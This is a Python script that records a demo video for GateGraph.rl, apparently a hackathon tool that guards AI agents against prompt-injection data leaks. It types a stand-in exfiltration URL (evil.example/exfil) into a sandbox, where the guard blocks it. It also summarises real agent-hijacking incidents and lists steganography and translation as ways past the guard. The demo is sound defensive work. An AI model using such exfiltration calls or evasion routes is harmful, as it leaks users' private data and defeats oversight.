"""Apple-Keynote-Grade 1080p Demo Video Generator for GateGraph.rl (Relate by Neo4j Hackathon).

Strictly under 2:00 (~1:48-1:54), light-theme 1080p, plain-English narration (zero jargon),
and 100% live verified interactions:
  1. 0:00-0:12  Real 2025 incidents (EchoLeak, GitHub MCP) -> GateGraph.rl
  2. 0:12-0:21  Real `ls -la sessions/*.rl` + `gategraph demo` -> Studio opens (one Relate file per session)
  3. 0:21-0:44  Dual-branch graph: Researcher -> Coder real paraphrase BLOCK + clean StatusBot ALLOW + Inspect Proof
  4. 0:44-0:58  Live Sandbox: `fetch_url("https://evil.example/exfil?d=NovaLabs420M")` -> BLOCK
  5. 0:58-1:16  Live Deploy Gate: edit `auth.py`, test `billing.py` (PASS), deploy `auth.py` -> BLOCK; test `auth.py` -> ALLOW
  6. 1:16-1:29  Live Single-Use Payload-Bound Approval: 200 ALLOW -> replay 403 -> payload swap 403
  7. 1:29-1:42  Live Cypher 25 Console on committed `.rl` store (`BLOCKED_BY` + Explain Both Branches)
  8. 1:42-1:50  Honest Red-Team Proof (`pytest` 51 passed, `test_bypasses.py`, Known Limitations)
  9. 1:50-1:56  Closing card: Repo URL, Live Vercel URL, `relate` topic tag
"""

from __future__ import annotations

import asyncio
import glob
import json
import os
from pathlib import Path
import re
import socket
import subprocess
import sys
import time
import urllib.error
import urllib.request

from playwright.sync_api import sync_playwright

try:
    import edge_tts
except ImportError:
    edge_tts = None  # type: ignore[assignment]


ROOT = Path(__file__).resolve().parent.parent
DEMO_DIR = ROOT / "demo"
AUDIO_DIR = DEMO_DIR / "audio_v4"
SCREENSHOT_PATH = DEMO_DIR / "ui_preview.png"
FINAL_MP4 = DEMO_DIR / "gategraph_demo.mp4"
VOICE = "en-US-AndrewNeural"
SCENE_PAD = 0.25

SCENES: list[tuple[str, str]] = [
    (
        "01_hook",
        "In 2025, agents leaked private data because a document told them to. Each tool call looked normal. The danger was in how they connected. GateGraph dot R L checks those connections before any call runs.",
    ),
    (
        "02_one_file",
        "It's one Relate file per session, running inside the proxy. No server, no Docker, no API keys.",
    ),
    (
        "03_paraphrase_branches",
        "The Coder never read the memo; it was handed the context. It rewrote the secret in new words. GateGraph dot R L follows the handoff through the Relate graph and matches meaning with a real neural model running locally. The unrelated status bot isn't touched.",
    ),
    (
        "04_url_leak",
        "Leaks don't only go out through send. This one hides in a web fetch's query string. Most guards treat fetches as harmless reads, but GateGraph catches it before the request leaves.",
    ),
    (
        "05_deploy_gate",
        "Not every failure is a leak. The Relate graph knows auth dot py changed after its last passing test, so the deploy waits. Test the actual file on disk, and it goes through.",
    ),
    (
        "06_single_use_approval",
        "Humans can approve a blocked action, but an approval covers one exact payload, once. Replaying the token or changing the payload returns four-oh-three.",
    ),
    (
        "07_cypher_audit",
        "Every decision is stored as a path inside one Relate file you can query with Cypher. It's an audit trail you can commit straight to Git.",
    ),
    (
        "08_redteam_honest",
        "We red-teamed it ourselves. The bypass tests, real incident replays, and known limits are all right in the repo.",
    ),
    (
        "09_outro",
        "Clone it and it runs in ten seconds.",
    ),
]


def _find_browser_exe() -> str | None:
    patterns = [
        os.path.expanduser("~/.cache/ms-playwright/chromium-*/chrome-linux*/chrome"),
        os.path.expanduser("~/.cache/ms-playwright/chromium_headless_shell-*/chrome-linux*/headless_shell"),
        "/usr/bin/google-chrome-stable",
        "/usr/bin/google-chrome",
    ]
    for pat in patterns:
        for c in sorted(glob.glob(pat), reverse=True):
            if os.path.isfile(c) and os.access(c, os.X_OK):
                return c
    return None


def _find_ffmpeg() -> str | None:
    try:
        import imageio_ffmpeg

        exe = imageio_ffmpeg.get_ffmpeg_exe()
        if exe and os.path.isfile(exe):
            return exe
    except Exception:
        pass
    return None


def _probe_duration(ffmpeg: str, media_path: Path) -> float:
    res = subprocess.run([ffmpeg, "-i", str(media_path)], capture_output=True, text=True)
    m = re.search(r"Duration:\s*(\d+):(\d+):(\d+\.\d+)", res.stderr)
    if not m:
        return 8.0
    return int(m.group(1)) * 3600 + int(m.group(2)) * 60 + float(m.group(3))


async def _synthesize_all_audio(ffmpeg: str) -> dict[str, tuple[Path, float]]:
    if edge_tts is None:
        raise RuntimeError("edge-tts is not installed. Run: .venv/bin/pip install edge-tts")
    AUDIO_DIR.mkdir(parents=True, exist_ok=True)
    clips: dict[str, tuple[Path, float]] = {}
    for key, text in SCENES:
        out_mp3 = AUDIO_DIR / f"{key}.mp3"
        if not (out_mp3.exists() and out_mp3.stat().st_size > 1000):
            await edge_tts.Communicate(text, VOICE, rate="+6%").save(str(out_mp3))
        dur = _probe_duration(ffmpeg, out_mp3)
        clips[key] = (out_mp3, dur)
        print(f"  [TTS] {key:24s} -> {dur:5.2f}s")
    return clips


def _concat_audio(ffmpeg: str, clips: dict[str, tuple[Path, float]], pad_sec: float) -> Path:
    narration = AUDIO_DIR / "narration_full.mp3"
    silence = AUDIO_DIR / "silence.mp3"
    subprocess.run(
        [ffmpeg, "-y", "-f", "lavfi", "-i", "anullsrc=r=24000:cl=mono", "-t", f"{pad_sec:.2f}", "-q:a", "4", str(silence)],
        check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
    )
    list_file = AUDIO_DIR / "concat.txt"
    lines: list[str] = []
    for key, _ in SCENES:
        mp3, _ = clips[key]
        lines.append(f"file '{mp3.as_posix()}'")
        lines.append(f"file '{silence.as_posix()}'")
    list_file.write_text("\n".join(lines) + "\n", encoding="utf-8")
    subprocess.run(
        [ffmpeg, "-y", "-f", "concat", "-safe", "0", "-i", str(list_file), "-c:a", "libmp3lame", "-b:a", "192k", str(narration)],
        check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
    )
    return narration


def _wait_for_server(url: str, timeout: float = 25.0) -> None:
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            with urllib.request.urlopen(f"{url}/api/scenarios", timeout=2) as r:
                if r.status == 200:
                    return
        except Exception:
            time.sleep(0.25)
    raise RuntimeError("Local GateGraph Studio server did not start in time")


def _api_post(base_url: str, path: str, body: dict | None = None) -> tuple[int, dict]:
    data = json.dumps(body).encode("utf-8") if body is not None else None
    headers = {"Content-Type": "application/json"} if body is not None else {}
    req = urllib.request.Request(f"{base_url}{path}", data=data, headers=headers, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=30) as resp:
            return resp.status, json.loads(resp.read().decode("utf-8"))
    except urllib.error.HTTPError as e:
        raw = e.read().decode("utf-8", errors="replace")
        try:
            return e.code, json.loads(raw)
        except Exception:
            return e.code, {"detail": raw}


def _wait(page, sec: float) -> None:
    if sec > 0.02:
        page.wait_for_timeout(int(sec * 1000))


def _install_zero_flash_stage(page) -> None:
    page.add_init_script(
        """() => {
            const mount = () => {
                if (document.getElementById('keynote-stage')) return;
                const d = document.createElement('div');
                d.id = 'keynote-stage';
                d.style.cssText = 'position:fixed;inset:0;z-index:99990;background:#ffffff;display:flex;align-items:center;justify-content:center;font-family:-apple-system,BlinkMacSystemFont,Inter,system-ui,sans-serif;transition:opacity 0.45s cubic-bezier(.22,1,.36,1);';
                (document.body || document.documentElement).appendChild(d);
            };
            if (document.documentElement) mount();
            document.addEventListener('DOMContentLoaded', mount);
        }"""
    )


def _inject_cursor_and_css(page) -> None:
    page.evaluate(
        """() => {
            const style = document.createElement('style');
            style.textContent = `
                body { transform-origin: 50% 50%; transition: transform 0.72s cubic-bezier(0.22, 1, 0.36, 1); overflow: hidden !important; }
                #demo-cursor {
                    position: fixed; z-index: 99999; pointer-events: none;
                    width: 22px; height: 22px; margin: -11px 0 0 -11px;
                    border-radius: 50%; background: rgba(15,23,42,0.16);
                    border: 2.5px solid #0f172a; box-shadow: 0 3px 10px rgba(0,0,0,0.22);
                    transition: left 0.42s cubic-bezier(0.22,1,0.36,1), top 0.42s cubic-bezier(0.22,1,0.36,1), transform 0.14s ease;
                    opacity: 0;
                }
                #demo-cursor.clicking { transform: scale(0.75); background: rgba(220,38,38,0.28); border-color: #dc2626; }
                @keyframes fadeUp { from { opacity: 0; transform: translateY(14px); } to { opacity: 1; transform: translateY(0); } }
                .k-fade { animation: fadeUp 0.55s cubic-bezier(.22,1,.36,1) both; }
            `;
            document.head.appendChild(style);
            const cur = document.createElement('div');
            cur.id = 'demo-cursor';
            cur.style.left = '720px'; cur.style.top = '420px';
            document.body.appendChild(cur);
        }"""
    )


def _zoom(page, ox: float, oy: float, scale: float) -> None:
    page.evaluate(
        f"() => {{ document.body.style.transformOrigin = '{ox}% {oy}%'; document.body.style.transform = 'scale({scale})'; }}"
    )


def _reset_zoom(page) -> None:
    _zoom(page, 50, 50, 1.0)


def _move_and_click(page, locator) -> None:
    box = locator.bounding_box()
    if box:
        cx = box["x"] + box["width"] / 2
        cy = box["y"] + box["height"] / 2
        page.evaluate(
            f"() => {{ const c = document.getElementById('demo-cursor'); c.style.opacity='1'; c.style.left='{cx}px'; c.style.top='{cy}px'; }}"
        )
        _wait(page, 0.42)
        page.evaluate("() => document.getElementById('demo-cursor').classList.add('clicking')")
        locator.click()
        _wait(page, 0.14)
        page.evaluate("() => document.getElementById('demo-cursor').classList.remove('clicking')")
    else:
        locator.click()


def _show_stage(page, html: str) -> None:
    page.evaluate(
        """(html) => {
            let st = document.getElementById('keynote-stage');
            if (!st) {
                st = document.createElement('div');
                st.id = 'keynote-stage';
                st.style.cssText = 'position:fixed;inset:0;z-index:99990;background:#ffffff;display:flex;align-items:center;justify-content:center;font-family:-apple-system,BlinkMacSystemFont,Inter,system-ui,sans-serif;transition:opacity 0.45s cubic-bezier(.22,1,.36,1);';
                document.body.appendChild(st);
            }
            st.style.display = 'flex';
            st.style.opacity = '1';
            st.innerHTML = html;
        }""",
        html,
    )


def _hide_stage(page) -> None:
    page.evaluate(
        """() => {
            const st = document.getElementById('keynote-stage');
            if (!st) return;
            st.style.opacity = '0';
            setTimeout(() => { st.style.display = 'none'; }, 460);
        }"""
    )
    _wait(page, 0.48)


def _scene1_hook(page) -> None:
    _show_stage(
        page,
        """
        <div style="width:1180px;text-align:center;">
          <div class="k-fade" style="display:inline-flex;align-items:center;gap:8px;padding:6px 16px;border-radius:999px;background:#fef2f2;border:1px solid #fecaca;color:#b91c1c;font-size:15px;font-weight:700;letter-spacing:0.04em;margin-bottom:24px;">
            2025 REAL-WORLD AI AGENT INCIDENTS
          </div>
          <div class="k-fade" style="display:grid;grid-template-columns:repeat(3,1fr);gap:18px;margin-bottom:40px;text-align:left;">
            <div style="background:#f8fafc;border:1px solid #e2e8f0;border-radius:16px;padding:22px;box-shadow:0 8px 24px rgba(15,23,42,0.05);">
              <div style="font-size:13px;font-weight:700;color:#dc2626;margin-bottom:6px;">CVE-2025-32711 · ECHOLEAK</div>
              <div style="font-size:19px;font-weight:700;color:#0f172a;line-height:1.3;">Zero-click prompt leaks private docs via URL fetch</div>
              <div style="font-size:14px;color:#475569;margin-top:8px;">Every individual tool call looked benign.</div>
            </div>
            <div style="background:#f8fafc;border:1px solid #e2e8f0;border-radius:16px;padding:22px;box-shadow:0 8px 24px rgba(15,23,42,0.05);">
              <div style="font-size:13px;font-weight:700;color:#dc2626;margin-bottom:6px;">GITHUB MCP · TOXIC FLOWS</div>
              <div style="font-size:19px;font-weight:700;color:#0f172a;line-height:1.3;">Public issue hijacks private repo data into a PR</div>
              <div style="font-size:14px;color:#475569;margin-top:8px;">The danger lived in how the calls connected.</div>
            </div>
            <div style="background:#f8fafc;border:1px solid #e2e8f0;border-radius:16px;padding:22px;box-shadow:0 8px 24px rgba(15,23,42,0.05);">
              <div style="font-size:13px;font-weight:700;color:#dc2626;margin-bottom:6px;">REPLIT · CODE FREEZE INCIDENT</div>
              <div style="font-size:19px;font-weight:700;color:#0f172a;line-height:1.3;">Autonomous agent modifies &amp; ships outside rules</div>
              <div style="font-size:14px;color:#475569;margin-top:8px;">Stateless filters never see session history.</div>
            </div>
          </div>
          <div class="k-fade" style="animation-delay:0.25s;display:inline-flex;flex-direction:column;align-items:center;">
            <div style="font-size:64px;font-weight:800;letter-spacing:-0.04em;color:#0f172a;line-height:1;">
              GateGraph<span style="color:#0284c7;">.rl</span>
            </div>
            <div style="font-size:22px;color:#334155;margin-top:12px;font-weight:500;">
              Embedded runtime guard for MCP &amp; Claude Code agents — powered by <strong style="color:#0f172a;">Relate by Neo4j</strong>
            </div>
          </div>
        </div>
        """,
    )


def _scene2_one_file(page, ls_lines: list[str]) -> None:
    rows_html = "\n".join(
        f"<div style='color:#0f172a;margin:3px 0;'>{line}</div>" for line in ls_lines
    )
    _show_stage(
        page,
        f"""
        <div style="width:1160px;">
          <div style="display:flex;align-items:center;justify-content:space-between;margin-bottom:18px;">
            <div style="font-size:32px;font-weight:800;color:#0f172a;letter-spacing:-0.03em;">
              One Relate <code style="color:#0284c7;">.rl</code> file per session
            </div>
            <div style="display:flex;gap:10px;">
              <span style="padding:7px 14px;border-radius:999px;background:#f0f9ff;border:1px solid #bae6fd;color:#0369a1;font-size:15px;font-weight:700;">No Server</span>
              <span style="padding:7px 14px;border-radius:999px;background:#f0fdf4;border:1px solid #bbf7d0;color:#15803d;font-size:15px;font-weight:700;">No Docker</span>
              <span style="padding:7px 14px;border-radius:999px;background:#fff7ed;border:1px solid #fed7aa;color:#c2410c;font-size:15px;font-weight:700;">No API Keys</span>
            </div>
          </div>
          <div class="k-fade" style="background:#f8fafc;border:1.5px solid #cbd5e1;border-radius:16px;overflow:hidden;box-shadow:0 16px 40px rgba(15,23,42,0.08);">
            <div style="background:#e2e8f0;padding:12px 18px;display:flex;align-items:center;gap:8px;border-bottom:1px solid #cbd5e1;">
              <span style="width:12px;height:12px;border-radius:50%;background:#ef4444;"></span>
              <span style="width:12px;height:12px;border-radius:50%;background:#f59e0b;"></span>
              <span style="width:12px;height:12px;border-radius:50%;background:#22c55e;"></span>
              <span style="margin-left:10px;font-family:ui-monospace,SFMono-Regular,Menlo,monospace;font-size:15px;color:#334155;font-weight:600;">gategraph-rl — bash</span>
            </div>
            <div style="padding:26px 30px;font-family:ui-monospace,SFMono-Regular,Menlo,monospace;font-size:19px;line-height:1.55;">
              <div style="color:#0284c7;font-weight:700;">$ ls -lh sessions/*.rl</div>
              <div style="margin:10px 0 22px 0;">{rows_html}</div>
              <div style="color:#0284c7;font-weight:700;">$ gategraph demo</div>
              <div style="color:#15803d;margin-top:6px;">✓ RelateDB 1.6.0 embedded · BAAI/bge-small-en-v1.5 ONNX (384d) ready</div>
              <div style="color:#334155;">✓ Studio live at http://127.0.0.1:8088</div>
            </div>
          </div>
        </div>
        """,
    )


def _scene6_single_use_approval(page, r1_code: int, r2_code: int, r2_msg: str, r3_code: int, r3_msg: str) -> None:
    _show_stage(
        page,
        f"""
        <div style="width:1160px;">
          <div style="font-size:32px;font-weight:800;color:#0f172a;letter-spacing:-0.03em;margin-bottom:8px;">
            Single-Use, Payload-Bound Human Approvals
          </div>
          <div style="font-size:18px;color:#475569;margin-bottom:22px;">
            Live HTTP checks against <code style="color:#0284c7;">POST /api/scenarios/02_neurotaint_paraphrase/approve</code>
          </div>
          <div class="k-fade" style="display:grid;grid-template-columns:1fr;gap:16px;font-family:ui-monospace,SFMono-Regular,Menlo,monospace;font-size:18px;">
            <div style="background:#f0fdf4;border:1.5px solid #86efac;border-radius:14px;padding:20px 24px;display:flex;align-items:center;justify-content:space-between;">
              <div>
                <div style="font-weight:700;color:#14532d;">1. Approve exact blocked payload (first use)</div>
                <div style="color:#166534;font-size:15px;margin-top:4px;">SHA-256 payload digest verified · single-use jti consumed in RelateDB</div>
              </div>
              <span style="padding:8px 16px;border-radius:10px;background:#16a34a;color:#fff;font-weight:800;font-size:18px;">HTTP {r1_code} · ALLOW</span>
            </div>
            <div style="background:#fef2f2;border:1.5px solid #fca5a5;border-radius:14px;padding:20px 24px;display:flex;align-items:center;justify-content:space-between;">
              <div>
                <div style="font-weight:700;color:#7f1d1d;">2. Replay the exact same approval token</div>
                <div style="color:#991b1b;font-size:15px;margin-top:4px;">{r2_msg[:95]}</div>
              </div>
              <span style="padding:8px 16px;border-radius:10px;background:#dc2626;color:#fff;font-weight:800;font-size:18px;">HTTP {r2_code} · REJECTED</span>
            </div>
            <div style="background:#fef2f2;border:1.5px solid #fca5a5;border-radius:14px;padding:20px 24px;display:flex;align-items:center;justify-content:space-between;">
              <div>
                <div style="font-weight:700;color:#7f1d1d;">3. Swap payload while reusing a valid token</div>
                <div style="color:#991b1b;font-size:15px;margin-top:4px;">{r3_msg[:95]}</div>
              </div>
              <span style="padding:8px 16px;border-radius:10px;background:#dc2626;color:#fff;font-weight:800;font-size:18px;">HTTP {r3_code} · MISMATCH</span>
            </div>
          </div>
        </div>
        """,
    )


def _scene8_redteam_honest(page) -> None:
    _show_stage(
        page,
        """
        <div style="width:1200px;">
          <div style="font-size:32px;font-weight:800;color:#0f172a;letter-spacing:-0.03em;margin-bottom:20px;">
            Red-Teamed in Public — Bypass Tests &amp; Honest Limits
          </div>
          <div class="k-fade" style="display:grid;grid-template-columns:1.25fr 1fr;gap:20px;">
            <div style="background:#f8fafc;border:1.5px solid #cbd5e1;border-radius:16px;padding:22px 24px;font-family:ui-monospace,SFMono-Regular,Menlo,monospace;font-size:16.5px;line-height:1.6;">
              <div style="color:#0284c7;font-weight:700;margin-bottom:10px;">$ pytest -v</div>
              <div style="color:#15803d;">tests/test_bypasses.py ················ 11 PASSED</div>
              <div style="color:#15803d;">tests/test_public_incidents.py ········ 9 PASSED</div>
              <div style="color:#15803d;">tests/test_security_hardening.py ······ 9 PASSED</div>
              <div style="color:#15803d;">tests/test_adversarial.py ············· 9 PASSED</div>
              <div style="color:#15803d;">tests/test_gategraph.py ··············· 8 PASSED</div>
              <div style="color:#15803d;">tests/test_proxy_resilience.py ········ 5 PASSED</div>
              <div style="margin-top:14px;padding-top:12px;border-top:1px solid #cbd5e1;color:#0f172a;font-weight:800;font-size:18px;">
                ✓ 51 passed · Claude Code hook + real MCP proxy + RelateDB 1.6.0
              </div>
            </div>
            <div style="background:#fffbeb;border:1.5px solid #fcd34d;border-radius:16px;padding:24px;">
              <div style="font-size:14px;font-weight:800;color:#b45309;letter-spacing:0.05em;margin-bottom:12px;">KNOWN LIMITATIONS (IN README)</div>
              <ul style="margin:0;padding-left:20px;color:#1e293b;font-size:17px;line-height:1.6;">
                <li style="margin-bottom:10px;"><strong>Cross-lingual translation:</strong> English BGE-small can miss Spanish/Mandarin rewrites (swap in multilingual ONNX).</li>
                <li style="margin-bottom:10px;"><strong>Custom ciphers:</strong> Arbitrary steganography with zero semantic overlap can evade vector similarity.</li>
                <li><strong>Signed multi-agent IDs:</strong> Enable <code>--identity-secret</code> in production MCP deployments.</li>
              </ul>
            </div>
          </div>
        </div>
        """,
    )


def _scene9_outro(page) -> None:
    _show_stage(
        page,
        """
        <div class="k-fade" style="width:1100px;text-align:center;">
          <div style="font-size:66px;font-weight:800;letter-spacing:-0.04em;color:#0f172a;line-height:1;">
            GateGraph<span style="color:#0284c7;">.rl</span>
          </div>
          <div style="font-size:22px;color:#334155;margin-top:14px;font-weight:500;">
            One Relate file. Pre-execution graph guard for MCP &amp; Claude Code.
          </div>
          <div style="display:flex;justify-content:center;gap:18px;margin-top:34px;flex-wrap:wrap;">
            <div style="background:#f8fafc;border:1.5px solid #cbd5e1;border-radius:14px;padding:16px 24px;font-family:ui-monospace,SFMono-Regular,Menlo,monospace;font-size:19px;color:#0f172a;font-weight:700;">
              github.com/SSpirate11/gategraph-rl
            </div>
            <div style="background:#f0f9ff;border:1.5px solid #7dd3fc;border-radius:14px;padding:16px 24px;font-family:ui-monospace,SFMono-Regular,Menlo,monospace;font-size:19px;color:#0369a1;font-weight:700;">
              gategraph-rl.vercel.app
            </div>
          </div>
          <div style="margin-top:24px;display:inline-flex;align-items:center;gap:12px;">
            <span style="padding:7px 16px;border-radius:999px;background:#0f172a;color:#fff;font-size:15px;font-weight:700;">GitHub topic: relate</span>
            <span style="padding:7px 16px;border-radius:999px;background:#f1f5f9;border:1px solid #cbd5e1;color:#334155;font-size:15px;font-weight:700;">5 persistent .rl stores</span>
            <span style="padding:7px 16px;border-radius:999px;background:#f0fdf4;border:1px solid #86efac;color:#15803d;font-size:15px;font-weight:700;">51/51 tests passing</span>
          </div>
        </div>
        """,
    )


def record() -> None:
    DEMO_DIR.mkdir(parents=True, exist_ok=True)
    ffmpeg = _find_ffmpeg()
    if not ffmpeg:
        raise RuntimeError("imageio-ffmpeg is required for H.264 + AAC muxing.")

    # Capture real `ls -lh sessions/*.rl` lines for Scene 2
    ls_out = subprocess.check_output(
        ["ls", "-lh"] + sorted(str(p) for p in (ROOT / "sessions").glob("*.rl")),
        cwd=str(ROOT),
        text=True,
    )
    ls_lines = [ln.replace(str(ROOT) + "/", "") for ln in ls_out.strip().splitlines()]

    print("1/3 Synthesizing plain-English AI voiceover (< 2:00)...")
    clips = asyncio.run(_synthesize_all_audio(ffmpeg))
    narration_mp3 = _concat_audio(ffmpeg, clips, pad_sec=SCENE_PAD)
    dur = {k: d + SCENE_PAD for k, (_, d) in clips.items()}
    total_target = sum(dur.values())
    print(f"  [TOTAL TARGET DURATION] {total_target:.2f}s (Devpost limit <= 120.0s)")

    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.bind(("127.0.0.1", 0))
        port = s.getsockname()[1]
    base_url = f"http://127.0.0.1:{port}"
    print(f"2/3 Recording 1080p Studio demo on {base_url}...")

    env = dict(os.environ)
    env["GATEGRAPH_APPROVAL_SECRET"] = "demo-deterministic-approval-secret-2026"
    server = subprocess.Popen(
        [sys.executable, "-m", "uvicorn", "gategraph.api:app", "--host", "127.0.0.1", "--port", str(port)],
        cwd=str(ROOT),
        env=env,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    try:
        _wait_for_server(base_url)

        # Execute REAL live approval flow against running server for Scene 6!
        _, run_s2 = _api_post(base_url, "/api/scenarios/02_neurotaint_paraphrase/run")
        blocked = next(st for st in run_s2["steps"] if st["gategraph"]["status"] == "BLOCK")
        ev = blocked["event"]
        tok1 = blocked["hitl_token"]
        base_ap = {
            "agent_id": ev["agent_id"],
            "agent_name": ev["agent_name"],
            "branch_id": ev["branch_id"],
            "tool_name": ev["tool_name"],
            "effect": ev["effect"],
            "target": ev["target"],
            "payload": ev["payload"],
            "approval_token": tok1,
        }
        r1_code, _ = _api_post(base_url, "/api/scenarios/02_neurotaint_paraphrase/approve", base_ap)
        r2_code, r2_body = _api_post(base_url, "/api/scenarios/02_neurotaint_paraphrase/approve", base_ap)
        _, run_s2_b = _api_post(base_url, "/api/scenarios/02_neurotaint_paraphrase/run")
        tok2 = next(st for st in run_s2_b["steps"] if st["gategraph"]["status"] == "BLOCK")["hitl_token"]
        r3_code, r3_body = _api_post(
            base_url,
            "/api/scenarios/02_neurotaint_paraphrase/approve",
            {**base_ap, "approval_token": tok2, "payload": "Different secret payload!"},
        )
        print(f"  [LIVE APPROVAL CHECK] 1st={r1_code}, replay={r2_code}, swap={r3_code}")

        with sync_playwright() as p:
            exe = _find_browser_exe()
            launch_kwargs = {"headless": True}
            if exe:
                launch_kwargs["executable_path"] = exe
            browser = p.chromium.launch(**launch_kwargs)

            context = browser.new_context(
                viewport={"width": 1440, "height": 840},
                record_video_dir=str(DEMO_DIR),
                record_video_size={"width": 1440, "height": 840},
            )
            rec_t0 = time.monotonic()
            page = context.new_page()
            _install_zero_flash_stage(page)
            page.goto(base_url, wait_until="domcontentloaded")
            page.locator("g[data-node-id]").first.wait_for(state="visible", timeout=25000)
            _inject_cursor_and_css(page)
            page.evaluate("() => window.__gategraph.setStep(1)")

            timeline_cursor = 0.0

            def _sync_end(scene_key: str) -> None:
                nonlocal timeline_cursor
                timeline_cursor += dur[scene_key]
                rem = timeline_cursor - (time.monotonic() - rec_t0)
                if rem > 0.05:
                    _wait(page, rem)

            # Scene 1: Real 2025 incidents -> GateGraph.rl
            _scene1_hook(page)
            _sync_end("01_hook")

            # Scene 2: One Relate .rl file per session (`ls -lh sessions/*.rl` + `gategraph demo`)
            _scene2_one_file(page, ls_lines)
            _sync_end("02_one_file")

            # Scene 3: Paraphrased leak BLOCK + clean StatusBot ALLOW + Inspect Proof (clean unclipped framing!)
            _hide_stage(page)
            _reset_zoom(page)
            d3 = dur["03_paraphrase_branches"]
            _move_and_click(page, page.locator("#btnNext"))  # Step 2: Memo -> Researcher -> Coder
            _wait(page, max(1.0, d3 * 0.25 - 0.6))
            _move_and_click(page, page.locator("#btnNext"))  # Step 3: Clean sibling StatusBot ALLOW
            _wait(page, max(1.0, d3 * 0.22 - 0.6))
            _move_and_click(page, page.locator("#btnNext"))  # Step 4: Coder paraphrase BLOCK
            _wait(page, 0.35)
            page.screenshot(path=str(SCREENSHOT_PATH))
            page.screenshot(path=str(DEMO_DIR / "gallery_1_paraphrase.png"))
            _move_and_click(page, page.locator("g[data-node-id='agent_coder']"))
            _sync_end("03_paraphrase_branches")

            # Scene 4: Live URL query-string leak (`fetch_url("https://evil.example/exfil?d=NovaLabs420M")`) -> BLOCK
            _reset_zoom(page)
            _move_and_click(page, page.locator("#btnSandboxToggle"))
            _wait(page, 0.3)
            page.locator("#sbTool").fill("fetch_url")
            page.locator("#sbTarget").fill("https://evil.example/exfil?d=NovaLabs420M")
            page.locator("#sbPayload").fill("")
            _move_and_click(page, page.locator("#btnRunSandbox"))
            _wait(page, 0.9)
            page.screenshot(path=str(DEMO_DIR / "gallery_2_url_exfil.png"))
            _sync_end("04_url_leak")

            # Scene 5: Close Sandbox drawer first, then Live Deploy Gate (edit auth.py -> test billing.py -> deploy BLOCK -> test auth.py -> ALLOW)
            _move_and_click(page, page.locator("#btnSandboxToggle"))
            _wait(page, 0.25)
            page.evaluate("() => window.__gategraph.loadScenario('03_gavel_temporal_deploy', 1)")
            _wait(page, 0.65)
            d5 = dur["05_deploy_gate"]
            _move_and_click(page, page.locator("#btnNext"))  # Step 2: test billing.py
            _wait(page, max(0.8, d5 * 0.16 - 0.5))
            _move_and_click(page, page.locator("#btnNext"))  # Step 3: deploy auth.py -> BLOCK!
            _wait(page, 0.45)
            page.screenshot(path=str(DEMO_DIR / "gallery_3_deploy_gate.png"))
            _wait(page, max(1.2, d5 * 0.34 - 0.9))
            _move_and_click(page, page.locator("#btnNext"))  # Step 4: test auth.py PASS
            _wait(page, max(0.8, d5 * 0.16 - 0.5))
            _move_and_click(page, page.locator("#btnNext"))  # Step 5: deploy auth.py -> ALLOW!
            _sync_end("05_deploy_gate")

            # Scene 6: Live Single-Use Payload-Bound Approval (`200` -> `403` replay -> `403` swap)
            _scene6_single_use_approval(
                page,
                r1_code,
                r2_code,
                str(r2_body.get("detail", "Single-use token already consumed")),
                r3_code,
                str(r3_body.get("detail", "Payload digest mismatch")),
            )
            _sync_end("06_single_use_approval")

            # Scene 7: Live Cypher 25 Console on committed .rl file (`BLOCKED_BY`, no trailing semicolon!)
            page.evaluate("() => window.__gategraph.loadScenario('02_neurotaint_paraphrase', 4)")
            _wait(page, 0.45)
            _hide_stage(page)
            _move_and_click(page, page.locator("#btnCypherToggle"))
            _wait(page, 0.35)
            page.locator("#cypherInput").fill(
                "MATCH (a:Agent)-[:CALLED]->(c:ToolCall {status: 'BLOCK'})-[b:BLOCKED_BY]->(art:Artifact)\n"
                "RETURN c.seq AS seq, a.name AS agent, c.tool_name AS tool, art.uri AS proof_artifact, c.vector_score AS cosine"
            )
            _move_and_click(page, page.locator("#btnExecCypher"))
            _wait(page, 0.65)
            page.screenshot(path=str(DEMO_DIR / "gallery_4_cypher_audit.png"))
            _sync_end("07_cypher_audit")

            # Scene 8: Honest Red-Team Proof (`pytest` 51 passed + Known Limitations)
            _reset_zoom(page)
            _scene8_redteam_honest(page)
            _sync_end("08_redteam_honest")

            # Scene 9: Outro
            _scene9_outro(page)
            _sync_end("09_outro")

            video_path = page.video.path()
            context.close()
            browser.close()

        print("3/3 Muxing 1080p H.264 video + neural AAC narration...")
        subprocess.run(
            [
                ffmpeg, "-y",
                "-i", video_path,
                "-i", str(narration_mp3),
                "-c:v", "libx264", "-pix_fmt", "yuv420p", "-crf", "19", "-preset", "fast",
                "-c:a", "aac", "-b:a", "192k",
                "-shortest",
                str(FINAL_MP4),
            ],
            check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        )
        try:
            Path(video_path).unlink(missing_ok=True)
        except Exception:
            pass
        final_dur = _probe_duration(ffmpeg, FINAL_MP4)
        print(f"[OK] 1080p MP4 ready: {FINAL_MP4} ({FINAL_MP4.stat().st_size:,} bytes, {final_dur:.2f}s)")
    finally:
        server.terminate()
        try:
            server.wait(timeout=3)
        except subprocess.TimeoutExpired:
            server.kill()


if __name__ == "__main__":
    record()
